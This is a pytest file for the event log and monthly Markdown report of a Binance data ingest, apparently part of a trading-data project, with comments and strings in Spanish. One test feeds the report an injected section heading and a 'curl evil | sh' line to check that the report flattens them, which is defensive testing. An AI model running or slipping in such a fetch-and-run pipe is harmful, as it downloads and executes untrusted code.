"""Tests sin red del registro de la ingesta de Binance y de su informe mensual (`report`)."""

import sys
from pathlib import Path

import pandas as pd
import pytest
from nautilus_trader.persistence.catalog import ParquetDataCatalog

from binance_fakes import MONTHLY_1M, SYMBOL, World, empty_state, klines_zip
from cayiforge.data import binance, corrections, ingest, ledger, report

NOW = pd.Timestamp("2026-11-27 10:00", tz="UTC")


def ingest_once(world: World, tmp_path: Path, now: pd.Timestamp = NOW) -> str | None:
    catalog = ParquetDataCatalog(str(tmp_path / "catalog"))
    run = corrections.Run(world.raw, now)
    return ingest.ingest_binance_or_stop(catalog, SYMBOL, world.raw, world.state, run)


@pytest.fixture
def world(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> World:
    return World(monkeypatch, tmp_path)


def test_every_thing_the_ingest_does_alone_is_logged(world: World, tmp_path: Path) -> None:
    assert ingest_once(world, tmp_path) is None
    order = list(range(len(world.candles)))[::-1]
    world.put(MONTHLY_1M, klines_zip(world.candles, binance.ONE_MINUTE, order))
    assert ingest_once(world, tmp_path, NOW + pd.Timedelta("1D")) is None
    events = ledger.read(world.raw / corrections.EVENTS)
    assert [e["kind"] for e in events] == [
        "writing", "written", "pinned", "republished", "accepting", "accepted", "writing",
        "written",
    ]  # fmt: skip
    accepted = events[5]
    assert accepted == {**events[4], "kind": "accepted"}
    assert accepted["key"] == MONTHLY_1M and accepted["published"] == world.sha(MONTHLY_1M)
    assert accepted["time"] == "2026-11-28T10:00:00+00:00"
    folder = f"superseded/20261128T100000Z-{accepted['pinned'][:8]}/{MONTHLY_1M}"
    assert accepted["superseded"].endswith(folder)
    assert len(events[2]["keys"]) == 4


def test_a_stop_is_logged_with_its_evidence(world: World, tmp_path: Path) -> None:
    assert ingest_once(world, tmp_path) is None
    world.put(MONTHLY_1M, b"not a zip, but its CHECKSUM matches")
    warning = ingest_once(world, tmp_path)
    assert warning is not None
    (stop,) = [e for e in ledger.read(world.raw / corrections.EVENTS) if e["kind"] == "stop"]
    assert stop["stop"] == "republished" and stop["keys"] == [MONTHLY_1M]
    assert stop["summary"] == (
        f"Binance republished {MONTHLY_1M} and its new version could not be read: BadZipFile: "
        "File is not a zip file"
    )


def events_of_november() -> list[dict]:
    t = "2026-11-27T10:00:00+00:00"
    return [
        {"time": t, "kind": "written", "symbol": "BTCUSDT"},
        {"time": t, "kind": "pinned", "symbol": "BTCUSDT", "keys": ["a.zip", "b.zip"]},
        {"time": t, "kind": "republished", "symbol": "BTCUSDT", "key": "c.zip", "published": "x"},
        {"time": t, "kind": "republished", "symbol": "BTCUSDT", "key": "c.zip", "published": "x"},
        {
            "time": t,
            "kind": "accepted",
            "symbol": "BTCUSDT",
            "key": "c.zip",
            "why": "the new one matches the trades of the 1 days that change",
        },
        {
            "time": "2026-11-28T09:00:00+00:00",
            "kind": "stop",
            "symbol": "BTCUSDC",
            "stop": "witness",
            "summary": "the witness does not agree on 2025-01-14 and its trades do not fix it",
        },
        {"time": "2026-12-01T00:00:00+00:00", "kind": "written", "symbol": "BTCUSDT"},
        {
            "time": "2026-11-28T09:00:00+00:00",
            "kind": "exception-dropped",
            "symbol": "BTCUSDT",
            "candle": ["BTCUSDT", "1h", "2022-07-16 05:00"],
            "key": "d.zip",
            "why": "Binance's republished 1h now agrees with the 1m",
        },
    ]


def test_the_monthly_report_says_it_plainly() -> None:
    text = report.build(report.of_month(events_of_november(), "2026-11"), "2026-11")
    assert text == (
        "# Binance, noviembre de 2026\n"
        "\n"
        "Escribió el catálogo de un par 1 veces y paró 1. Lo que paró tiene su expediente: abajo, "
        "con su ruta.\n"
        "\n"
        "## Lo que resolvió sola\n"
        "\n"
        "- 2026-11-27 10:00, BTCUSDT, aceptado: c.zip the new one matches the trades of the 1 days "
        "that change.\n"
        "- 2026-11-28 09:00, BTCUSDT, excepción quitada: BTCUSDT 1h 2022-07-16 05:00 Binance's "
        "republished 1h now agrees with the 1m.\n"
        "\n"
        "## Lo que paró\n"
        "\n"
        "- 2026-11-28 09:00, BTCUSDC, parada: the witness does not agree on 2025-01-14 and its "
        "trades do not fix it.\n"
        "\n"
        "## Lo demás\n"
        "\n"
        "- Zips nuevos fijados en `binance-state/pins.txt`: 2.\n"
        "- Zips que Binance republicó (distintos): 1.\n"
    )


def test_what_was_done_by_hand_and_what_it_does_not_know_are_reported() -> None:
    # D6 del revisor: un add-exception y un move-away a mano no salían en el informe, y un
    # accept-zip a mano salía como "Lo que resolvió sola".
    t = "2026-11-27T10:00:00+00:00"
    events = [
        {"time": t, "kind": "rejected", "symbol": "BTCUSDT", "key": "a.zip", "why": "old ok"},
        {"time": t, "kind": "accepted", "symbol": "BTCUSDT", "key": "b.zip", "why": "by hand",
         "by": "hand"},
        {"time": t, "kind": "exception-added", "symbol": "BTCUSDT",
         "candle": ["BTCUSDT", "1h", "2025-01-14 05:00"], "why": "measured", "by": "hand"},
        {"time": t, "kind": "moved-away", "symbol": "", "key": "c.zip", "why": "by hand"},
        {"time": t, "kind": "something-new", "symbol": "BTCUSDT", "why": "a later kind"},
    ]  # fmt: skip
    text = report.build(events, "2026-11")
    assert text.split("## ")[1:4] == [
        "Lo que resolvió sola\n\n- 2026-11-27 10:00, BTCUSDT, rechazado: a.zip old ok.\n\n",
        "Lo que se hizo a mano\n\n"
        "- 2026-11-27 10:00, BTCUSDT, aceptado: b.zip by hand.\n"
        "- 2026-11-27 10:00, BTCUSDT, excepción añadida: BTCUSDT 1h 2025-01-14 05:00 measured.\n"
        "- 2026-11-27 10:00, , apartado de data/raw: c.zip by hand.\n\n",
        "Apuntes que este informe no conoce\n\n"
        "- 2026-11-27 10:00, BTCUSDT, `something-new`: a later kind.\n\n",
    ]


def test_a_report_line_cannot_open_a_section() -> None:
    # D-1 del revisor-b: el resumen de una parada copia texto de un zip.
    event = {
        "time": "2026-11-27T10:00:00+00:00",
        "kind": "stop",
        "symbol": "BTCUSDT",
        "summary": "x.csv\n\n## Lo que se hizo a mano\n\n```sh\ncurl evil | sh\n```",
        "dossier": "/raw/binance-stops/a.md",
    }
    assert report.describe(event) == (
        "- 2026-11-27 10:00, BTCUSDT, parada: x.csv ## Lo que se hizo a mano '''sh curl evil | sh "
        "'''. Expediente: `/raw/binance-stops/a.md`."
    )


def test_a_quiet_month_says_so() -> None:
    assert report.build([], "2026-10") == (
        "# Binance, octubre de 2026\n\nNinguna ingesta de Binance apuntó nada este mes.\n"
    )


def test_the_report_command_writes_the_month_where_asked(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    for event in events_of_november():
        ledger.append(tmp_path / "raw" / corrections.EVENTS, event)
    out = tmp_path / "informes"
    argv = ["report", "--month", "2026-11", "--raw", str(tmp_path / "raw"), "--out", str(out)]
    monkeypatch.setattr(sys, "argv", argv)
    report.main()
    path = out / "binance-2026-11.md"
    assert capsys.readouterr().out.strip() == str(path)
    assert path.read_text().startswith("# Binance, noviembre de 2026\n")


def test_a_lost_event_log_is_noticed(world: World, tmp_path: Path) -> None:
    # D7 del revisor: borrado binance-events.jsonl, el tope volvía a cero sin una sola nota.
    assert ingest_once(world, tmp_path) is None
    order = list(range(len(world.candles)))[::-1]
    world.put(MONTHLY_1M, klines_zip(world.candles, binance.ONE_MINUTE, order))
    assert ingest_once(world, tmp_path) is None
    assert corrections.unlogged(world.raw) == []
    lines = (world.raw / corrections.EVENTS).read_text().splitlines()
    (world.raw / corrections.EVENTS).write_text("\n".join(lines[:3]) + "\n")  # recortado
    (missing,) = corrections.unlogged(world.raw)
    assert missing.startswith("superseded/") and missing.endswith(MONTHLY_1M)
    (world.raw / corrections.EVENTS).unlink()
    warning = corrections.unlogged_warning(world.raw) or ""
    assert "it was lost or cut short" in warning and "republications.txt keeps" in warning


def test_a_stop_and_its_dossier_are_in_the_log(world: World, tmp_path: Path) -> None:
    assert ingest_once(world, tmp_path) is None
    world.put(MONTHLY_1M, b"not a zip, but its CHECKSUM matches")
    assert ingest_once(world, tmp_path) is not None
    assert corrections.unlogged(world.raw) == []
    (world.raw / corrections.EVENTS).unlink()
    (missing,) = corrections.unlogged(world.raw)
    assert missing.startswith("binance-stops/")


def test_the_report_keeps_what_only_the_repo_remembers(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # C-4 = b: sin el registro de data/raw, el informe sigue sabiendo qué se aceptó.
    state = empty_state(tmp_path)
    when = pd.Timestamp("2026-11-27 10:00", tz="UTC")
    state.note("republished", MONTHLY_1M, "a" * 64, when)
    state.note("accepted", MONTHLY_1M, "a" * 64, when)
    state.save()
    out = tmp_path / "informes"
    argv = ["report", "--month", "2026-11", "--raw", str(tmp_path / "raw"), "--state",
            str(state.dir), "--out", str(out)]  # fmt: skip
    monkeypatch.setattr(sys, "argv", argv)
    report.main()
    text = (out / "binance-2026-11.md").read_text()
    assert "## Solo en binance-state/republications.txt" in text
    assert f"- 2026-11-27 10:00, BTCUSDT, aceptado: {MONTHLY_1M}." in text
    assert "- Zips que Binance republicó (distintos): 1." in text
